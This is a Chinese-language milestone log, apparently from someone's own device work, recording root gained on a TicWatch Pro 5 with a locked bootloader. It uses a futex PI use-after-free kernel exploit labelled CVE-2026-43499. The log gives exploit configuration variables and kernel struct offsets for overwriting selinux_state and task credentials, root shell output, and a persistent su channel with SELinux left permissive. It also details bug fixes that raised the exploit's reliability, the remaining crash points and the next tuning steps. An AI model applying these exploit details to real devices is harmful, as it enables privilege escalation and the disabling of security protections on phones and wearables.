# 里程碑：TicWatch Pro 5（dace）**锁定 bootloader 下取得 root** —— 2026-10-07 03:53

> 目标状态：bootloader **保持锁定**（`ro.boot.flash.locked=1`）、未刷任何分区、设备仍可用。
> exploit：CVE-2026-43499（futex PI UAF），上游 `YuKongA/ghostlock-app`；本机移植 `work/tools/ghostlock-app`。
> 证据目录：**`work/MILESTONE-2026-10-07-root/`**（`presteal40-a5.{log,native.log,ramoops.txt}` + `recipe-40.env`）
> 原始批次：`work/sweep-2026-10-07_034245/`（N=6，第 5 发命中）

## 1. 事件

```
-- [40] attempt 5/6  boot=ee360429
   -> DOORS-OPEN (t=10s) writes_landed=4 route_won=4 settled=17
[sweep] *** DOORS OPEN *** (presteal=40) -- stopping so the window can be used
```

## 2. 证据链（**四重独立见证**，全部来自这一发自己的日志/设备）

**(a) 日志归属判据**（防止"读到上一发的文件"）：
`gl.out` 首行 `=== launch Wed Oct 7 03:51:52 CST 2026 boot_id=ee360429-0903-4d12-89fc-1484d5145804 bin=gl218 ===`
—— boot_id 与 attempt 5 的 launch 行**逐字一致**。

**(b) 两次写各自落地 + 我新加的父侧见证**：

```
[*] waited 10900ms for the cred pair (cred/real_cred now match)
[+] payload creds normalised to uid=0 gid=0
[+] real_cred store verified: child real_cred uid 2000 -> 0        ← 父进程读 /proc/<child>/status 的 Uid:
[-] second shot (fresh page) routed=1 (verified=1)                 ← 诚实判定（不再是乐观 1）
[+] W2 witness: beacon lead_uid=0 -- child_task really is uid 0 (independent of the route)
```

**(c) payload 自己开门的标记 + shell**：

```
[GLROOT] payload: doors open
[GLROOT] shell up
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
enforce=Permissive
srw-rw-rw- 1 root root 0 … /data/local/tmp/glroot.sock
[+] root channel USABLE via the file channel (/data/local/tmp/.glreq -> .glout);
    `su` will work in this and the enforcing state
[*] [T+52759ms] exploit complete
```

**(d) 端到端验收（以 uid 2000 的普通 shell 身份发起）**：

```
$ adb shell /data/local/tmp/su -c id
uid=0(root) gid=0(root) groups=0(root) context=u:r:magisk:s0
$ adb shell /data/local/tmp/su -c "cat /proc/self/status | head -3"
Name:	cat
Umask:	0022
State:	R (running)
```

⇒ **一个外部可达、可执行任意命令的 root 通道**（file channel；payload 自述在 enforcing 下同样可用）。

## 3. 本次使用的配置（四道写 + 一个关键开关）

```
GHOSTLOCK_PRESTEAL=2            # D4 判定成立：目标 slab 页确定性落在 UNMOVABLE pageblock
GHOSTLOCK_W2_SECOND_FRESH=1     # 把 task->real_cred(+0x790) 作为独立 stage 写（闭合 cred 对）
GHOSTLOCK_PAIRS=48
GHOSTLOCK_PRESTEAL_PAIRS=40
GHOSTLOCK_W2_SECOND=            # 必须为空：同页第二枪在本机确定性失效
GHOSTLOCK_KEEP_PERMISSIVE=1
GHOSTLOCK_MAX_ATTEMPTS=5        # 配方默认
```
payload sha256 **`d42fa4914ea66d58…`（2,397,880 B）= 设备上的 `/data/local/tmp/gl218`**。

四道写全部落在 target 上（`writes_landed=4 route_won=4`）：
`W1 selinux_state → W2 task->cred → W2b init_cred+8 修复 → W2 task->real_cred`。

## 4. 与此前 20+ 发失败的分水岭：**本会话新找到的 5 个真缺陷**

| # | 缺陷 | 如何找到 | 效果 |
|---|---|---|---|
| 1 | `FAKE_TASK_USAGE_OFF` **0x40 应为 0x38** | 反汇编设备内核 `get_task_struct`/`put_task_struct`（`add x8,x0,#0x38` + `ldadd`） | 页内 fake task 的 `usage` 读到 0 ⇒ `get_task_struct` 触发 `refcount_t: addition on 0`（`+0xe88`）与 `underflow`（`+0x13fc`）。**修复后这两类 WARN 归零**（B5 2/5 → B6 0/3） |
| 2 | `stage_verify_ok(NULL,…)` **乐观返回 1** | 读 `retry_write_stage` 的预检查 + B5-a2 日志（`attempt 2/5` 之后**无 banner/无 route**却报 `routed=1`） | 该 stage 实际只写过 1 次，"成功"是编的 ⇒ 改为"无见证 ⇒ 用本次 route 的真实结果 `g_last_write_routed`" |
| 3 | **`real_cred` 那一半从未被真写** | B5/011804 日志里的 `cred pair never closed (cred=4294967168 real=2000)` + `main.c:2969-2971` 的 `_exit(3)` | 启用 `W2_SECOND_FRESH` 并给它**真见证**（父进程读 `/proc/<child>/status` 的 `Uid:`，`proc_pid_status` 反汇编证明它读 `task+0x790`） |
| 4 | `W2: cred` 因"管道无答案"**重复写 5 次** | B7-a2 出现 3 次 `=== W2: cred ===` | 子进程被 root 后不再服务管道 ⇒ 每次超时返回 0 ⇒ 一直重写到 `MAX_ATTEMPTS`。代价：walk×5、init_cred 连带损伤×5、并把 real_cred 拖过子进程 45 s 预算。**改用父侧 `CapEff` 判据**（shell cred 为 0、init_cred 为满） |
| 5 | （承接）漏 `cleanup_page_prepare_state()` / D4（`GHOSTLOCK_PRESTEAL=2`） | 上游逐行 / port 自己的偏离账本 | W2 落地 0/18→2/4；mode 2 让 `+0x4b8`（回收 miss）从"每发必现"降为偶发 |

**这次 `waited 10900ms for the cred pair`** —— 11 秒就闭合（远在 45 s 预算内），正是修复 #4 的直接收益。

## 5. 仍然存在的两个残余崩点（**不影响本次成功，但决定复现率**）

| 崩点 | 指令 | 含义 |
|---|---|---|
| `+0x1b0` | `ldar w8,[x27]`，`x27=[x28+0x38]` | `waiter->lock == 0` 的 NULL 解引用；实测 `x28` 落在 **vmalloc/内核栈**（= 我们的 stamp 所在的那条栈） ⇒ 怀疑那次 walk 用的 waiter 基址偏移了 0x18（页内 `S_W0+0x50` 恰好写的是 0） |
| `+0x4b8` | `ldr x8,[x0,#0x38]` | 故障地址是**用户 VA** ⇒ 页不是我们的（回收 miss） |

**复现率**：本批 N=6 → 1 次 doors-open（其余 4 发崩、1 发未跑就被停）。
⇒ 在收敛配置下约 **1/5–1/3 每发**，靠重试拿到（`presteal-sweep.sh` 会自动在命中时停止）。
`+0x1b0` 特别集中在**较晚的 walk**（第 4 个 = real_cred 那发）。

**下一个候选（零构建、且符合 A8"对齐上游"）**：`GHOSTLOCK_MCAST_TRIPLE_OFF=0x18`
—— `fops.c:511-517` 明写 `0x18` 是**上游**放置（`waiter+0x18` = `pi_tree_entry`）、`0` 是本移植的（`tree_entry`）；
该键**从未做过 A/B**。另可考虑把页内 `S_W0+0x48/0x50` 也填成有效指针（"每个被解引用的伪造字段都必须合法"）。

## 6. 设备状态与处置

- 命中后设备留在 **Permissive / `checkreqprot=0` / policy 已重载**（payload 自述：这两个才是 2026-10-02 那类洪水的成因，且加固后按 A7 属**受支持状态**）。
- 蓝牙 `crashed 0 times`；bootloader **仍锁定**；未写任何分区。
- 保留窗口的代价：audit 里每次 denial 都会记录；**用完后 `adb reboot` 即可清掉**（root 通道随之消失，需重跑 exploit）。
- 3 个残留进程（payload / 通道监听 / 其 su 子进程）。
